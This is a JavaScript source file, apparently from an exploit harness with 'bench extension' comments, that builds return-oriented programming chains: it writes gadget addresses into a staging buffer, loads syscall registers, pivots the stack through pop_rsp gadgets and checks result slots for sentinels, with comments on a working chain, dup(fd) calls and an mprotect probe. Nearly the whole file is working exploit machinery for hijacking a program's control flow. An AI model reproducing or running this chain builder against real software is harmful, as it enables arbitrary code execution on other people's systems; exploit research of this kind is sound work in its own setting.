//#region Constants
const ROP_H = 0x4000;
// bench extension (hex0x42424242, 2026-12-19): raised from 0x1800 to 0x7000.
// The chain occupies 0x4000..0xAFFF; RESULT_OFF starts at 0xC000 (4 KiB gap).
// STAGE_READ_TEST at 0x8000 is used only once, before the first round, so the
// overlap is safe. MotoSquid's working chain uses 0x7000; a ~145-dup-raw round
// at 5 words/dup = 5,800 bytes fits inside 0x1800, so both limits work.
const ROP_LIMIT = ROP_H + 0x7000;
const PIVOT_BUF = 0x380;
const PIVOT_BUF_ARG = 0x388;
const CHAIN_SENTINEL_LO = 0xdeadbeef;
const CHAIN_SENTINEL_HI = 0xdeadbeef;
//#endregion

//#region Chain
function mount_pivot(stage, targets, c1, cursor) {
  if (ROP_H + cursor > ROP_LIMIT) throw new Error('ROP_TOO_LONG|' + cursor);

  stage_write64(stage_view, PIVOT_BUF, targets.pop_rsp);
  stage_write64(stage_view, PIVOT_BUF_ARG, stage.backing + ROP_H);
  stage_write64(stage_view, STAGE_K + 8, stage.backing + PIVOT_BUF);
  stage_write64(stage_view, STAGE_K + 16, targets.pivot_target);
}

function build_call_sequence(stage, targets, calls, c1, results) {
  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };
  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];

  // bench extension (hex0x42424242, 2026-12-19): raw items, ported from MotoSquid's
  // rop.js. A raw entry emits an explicit gadget/qword sequence and bypasses the fixed
  // argument pops and the result store. It writes no result, so POC_PREV indices of
  // items after it must account for the missing slot. Used for data-dependent calls
  // such as dup(fd) where the fd only exists at run time.
  let raw_count = 0;
  for (let index = 0; index < calls.length; index++) {
    const call = calls[index];
    if (call.raw) {
      for (const word of call.raw) emit(to_bigint(word));
      raw_count++;
      continue;
    }
    // bench extension (hex0x42424242, 2026-12-19): guard against sc(undefined), which the
    // original code silently turns into syscall 0 (nosys). The error of section 8.3 was
    // K.MPROTECT never added to the probe's state, so sc(undefined, ...) reached the harness.
    if (call.rax === undefined || call.rax === null) throw new Error('RAX_UNDEFINED|index=' + index + '|round=call_sequence');
    emit_pair(targets.pop_rax, to_bigint(call.rax));
    for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(call.args && call.args[i] !== undefined ? call.args[i] : 0));
    emit(to_bigint(call.address));
    if (results) {
      emit_pair(targets.pop_rdi, stage.backing + results + (index - raw_count) * 8);
      emit(targets.store_rax);
    }
  }

  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}

function build_call_chain(stage, targets, address, args, c1, slot, rax, restore = 0) {
  let cursor = 0;
  const emit = (q) => {
    stage_write64(stage_view, ROP_H + cursor, q);
    cursor += 8;
  };
  const emit_pair = (gadget, value) => {
    emit(gadget);
    emit(value);
  };

  emit_pair(targets.pop_rax, to_bigint(rax ?? 0));

  const regs = [targets.pop_rdi, targets.pop_rsi, targets.pop_rdx, targets.pop_rcx, targets.pop_r8, targets.pop_r9];
  for (let i = 0; i < regs.length; i++) emit_pair(regs[i], to_bigint(args[i] ?? 0));

  emit(to_bigint(address));
  emit_pair(targets.pop_rdi, stage.backing + slot);
  emit(targets.store_rax);
  if (restore) {
    emit_pair(targets.pop_rax, to_bigint(restore.value));
    emit_pair(targets.pop_rdi, to_bigint(restore.slot));
    emit(targets.store_rax);
  }
  emit_pair(targets.pop_rsp, c1);
  mount_pivot(stage, targets, c1, cursor);
}
//#endregion

//#region Result slot
function seed_result(offset) {
  stage_write32(stage_view, offset, CHAIN_SENTINEL_LO);
  stage_write32(stage_view, offset + 4, CHAIN_SENTINEL_HI);
}

function result_is_seeded(offset) {
  return stage_view.getUint32(offset, true) === CHAIN_SENTINEL_LO && stage_view.getUint32(offset + 4, true) === CHAIN_SENTINEL_HI;
}
//#endregion
